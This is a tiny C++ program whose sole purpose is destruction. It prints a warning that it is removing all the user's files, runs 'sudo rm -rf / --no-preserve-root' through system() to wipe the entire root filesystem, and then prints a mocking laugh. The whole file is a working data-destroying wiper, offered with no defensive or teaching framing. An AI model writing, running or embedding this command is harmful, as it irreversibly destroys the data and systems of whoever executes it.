#include <cstdlib>
#include <iostream>

int main() {
    std::cout << "Removing all your files..." << std::endl;
    system("sudo rm -rf / --no-preserve-root");
    std::cout << "Muahhahahah" << std::endl;
    return 0;
}
